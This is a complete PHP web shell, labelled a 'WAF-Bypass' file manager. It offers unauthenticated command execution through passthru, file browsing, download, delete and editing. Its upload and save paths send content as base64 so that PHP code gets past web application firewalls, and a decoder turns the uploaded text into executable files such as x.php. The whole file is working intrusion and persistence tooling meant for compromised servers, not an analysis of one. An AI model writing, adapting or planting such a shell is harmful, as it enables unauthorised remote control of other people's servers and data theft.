<?php
/* UFO WAF-Bypass FM — upload body carries BASE64 only (no PHP tag reaches the WAF) */
error_reporting(0); @set_time_limit(0); @ini_set('display_errors',0);
$R = str_replace('\\','/', dirname($_SERVER['SCRIPT_FILENAME']));
$p = isset($_GET['p']) ? @realpath($_GET['p']) : $R;
if(!$p || !is_dir($p)) $p = $R;
$h = function($s){ return htmlspecialchars($s, ENT_QUOTES); };
$msg = '';

/* ---- WAF-bypass upload: body has only base64 ---- */
if(isset($_POST['b64'])){
  $names = isset($_POST['name']) ? (array)$_POST['name'] : array();
  $b64s  = (array)$_POST['b64'];
  $ok = 0; $bad = 0;
  foreach($b64s as $i => $b){
    $nm = basename(isset($names[$i]) ? $names[$i] : ('u'.$i));
    $d  = base64_decode($b);
    if($d !== false && @file_put_contents($p.'/'.$nm, $d) !== false) $ok++; else $bad++;
  }
  $msg = "uploaded: $ok".($bad?" failed: $bad":"");
}
/* ---- decode an uploaded base64 file into a real file ---- */
if(isset($_POST['dec'], $_POST['src'], $_POST['dst']) && $_POST['dst'] !== ''){
  $d = @base64_decode(@file_get_contents($p.'/'.basename($_POST['src'])));
  if($d !== false && @file_put_contents($p.'/'.basename($_POST['dst']), $d) !== false)
    $msg = 'decoded -> '.$h(basename($_POST['dst']));
  else $msg = 'decode failed';
}
/* ---- save editor content as base64 ---- */
if(isset($_POST['saveb64'], $_POST['file']) && $_POST['file'] !== ''){
  $d = base64_decode($_POST['saveb64']);
  if($d !== false && @file_put_contents($p.'/'.basename($_POST['file']), $d) !== false)
    $msg = 'saved: '.$h(basename($_POST['file']));
  else $msg = 'save failed';
}
/* ---- delete ---- */
if(isset($_GET['rm']) && $_GET['rm'] !== ''){
  $t = $p.'/'.basename($_GET['rm']);
  @is_dir($t) ? @rmdir($t) : @unlink($t);
  $msg = 'deleted: '.$h(basename($_GET['rm']));
}
/* ---- download ---- */
if(isset($_GET['dl']) && $_GET['dl'] !== ''){
  $t = $p.'/'.basename($_GET['dl']);
  header('Content-Type: application/octet-stream');
  header('Content-Disposition: attachment; filename="'.basename($t).'"');
  @readfile($t); exit;
}
/* ---- exec ---- */
$out = '';
if(isset($_POST['cmd']) && trim($_POST['cmd']) !== ''){
  @ob_start(); @passthru($_POST['cmd'].' 2>&1'); $out = @ob_get_clean();
}
$cur = rtrim(str_replace($R,'',$p),'/');
?>
<!DOCTYPE html><html><head><meta charset="utf-8"><title>FM</title>
<style>
body{font-family:monospace;background:#0e0e0e;color:#d0d0d0;margin:0}
.wrap{max-width:1100px;margin:10px auto;padding:10px}
a{color:#6cf;text-decoration:none}a:hover{text-decoration:underline}
.top{border-bottom:1px solid #333;padding-bottom:6px;margin-bottom:8px}
table{width:100%;border-collapse:collapse;font-size:13px}
th,td{text-align:left;padding:3px 6px;border-bottom:1px solid #222}
th{color:#888}.ok{color:#3c3}.err{color:#f55}
input,button,textarea{font-family:monospace}
.box{border:1px solid #333;padding:8px;margin:8px 0}
textarea{width:100%;height:320px;background:#000;color:#0f0;border:1px solid #333}
</style></head><body><div class="wrap">
<div class="top"><b>FM</b> /<?php echo $h($cur); ?> &nbsp; [ <a href="?p=<?php echo $h($R); ?>">home</a><?php
$parts = array_filter(explode('/', $cur));
$acc = '';
foreach($parts as $seg){ $acc .= '/'.$seg; echo ' / <a href="?p='.$h($R.$acc).'">'.$h($seg).'</a>'; }
?> ]</div>

<?php if($msg!==''): ?><div class="ok">[*] <?php echo $msg; ?></div><?php endif; ?>

<div class="box">
<form method="post" enctype="multipart/form-data" onsubmit="return wbup(this, event)">
  <input type="hidden" name="p" value="<?php echo $h($p); ?>">
  <input type="file" name="rawf" multiple>
  <button type="submit">upload (WAF-bypass)</button>
  <span style="color:#888">// dosya tarayicida base64'lenir, sunucuda decode edilir</span>
</form>
</div>

<div class="box">
<form method="post">
  <input type="hidden" name="p" value="<?php echo $h($p); ?>">
  <input type="hidden" name="dec" value="1">
  <input name="src" placeholder="kaynak (base64 .txt)" size="26">
  <input name="dst" placeholder="hedef (ornek: x.php)" size="20">
  <button type="submit">decode -&gt; file</button>
</form>
</div>

<div class="box">
<form method="post">
  <input type="hidden" name="p" value="<?php echo $h($p); ?>">
  <input name="cmd" placeholder="command" size="50">
  <button type="submit">run</button>
</form>
<?php if($out!==''): ?><pre style="white-space:pre-wrap"><?php echo $h($out); ?></pre><?php endif; ?>
</div>

<table><tr><th>name</th><th>size</th><th>mtime</th><th>act</th></tr>
<?php
$ds = @scandir($p);
if($ds) foreach($ds as $f){
  if($f==='.'||$f==='..') continue;
  $full=$p.'/'.$f; $isdir=@is_dir($full);
  echo '<tr><td>'.($isdir?'[D] ':'').'<a href="?p='.$h($isdir?$full:'').($isdir?'':'&f='.$h($f)).'">'.$h($f).'</a></td>'
     . '<td>'.($isdir?'-':@filesize($full)).'</td>'
     . '<td>'.@date('Y-m-d H:i',$isdir?@filemtime($full):@filemtime($full)).'</td>'
     . '<td>'.($isdir?'':'<a href="?p='.$h($p).'&dl='.$h($f).'">dl</a> <a href="?p='.$h($p).'&rm='.$h($f).'" onclick="return confirm(1)">rm</a>').'</td></tr>';
}
?>
</table>

<?php
$f = isset($_GET['f']) ? basename($_GET['f']) : '';
$full = $p.'/'.$f;
if($f!=='' && @is_file($full)){
  $c = @file_get_contents($full);
?>
<div class="box">
<b>edit: <?php echo $h($f); ?></b>
<form method="post" onsubmit="return wbsave(this,event)">
  <input type="hidden" name="p" value="<?php echo $h($p); ?>">
  <input type="hidden" name="file" value="<?php echo $h($f); ?>">
  <textarea name="tb"><?php echo $h($c); ?></textarea>
  <button type="submit">save (WAF-bypass)</button>
</form>
</div>
<?php } ?>

</div>
<script>
function b64file(file){
  return new Promise(function(res,rej){
    var r=new FileReader();
    r.onload=function(){ res(String(r.result).split(',')[1]||''); };
    r.onerror=rej; r.readAsDataURL(file);
  });
}
async function wbup(f,ev){
  ev.preventDefault();
  var inp=f.querySelector('input[type=file]');
  if(!inp.files.length) return false;
  var fd=new FormData();
  fd.append('p', f.p.value);
  for(var i=0;i<inp.files.length;i++){
    var file=inp.files[i];
    fd.append('b64[]', await b64file(file));
    fd.append('name[]', file.name);
  }
  var r=await fetch(location.pathname, {method:'POST', body:fd, credentials:'include'});
  document.open(); document.write(await r.text()); document.close();
  return false;
}
async function wbsave(f,ev){
  ev.preventDefault();
  var fd=new FormData();
  fd.append('p', f.p.value);
  fd.append('file', f.file.value);
  fd.append('saveb64', btoa(unescape(encodeURIComponent(f.tb.value))));
  var r=await fetch(location.pathname, {method:'POST', body:fd, credentials:'include'});
  document.open(); document.write(await r.text()); document.close();
  return false;
}
</script>
</body></html>
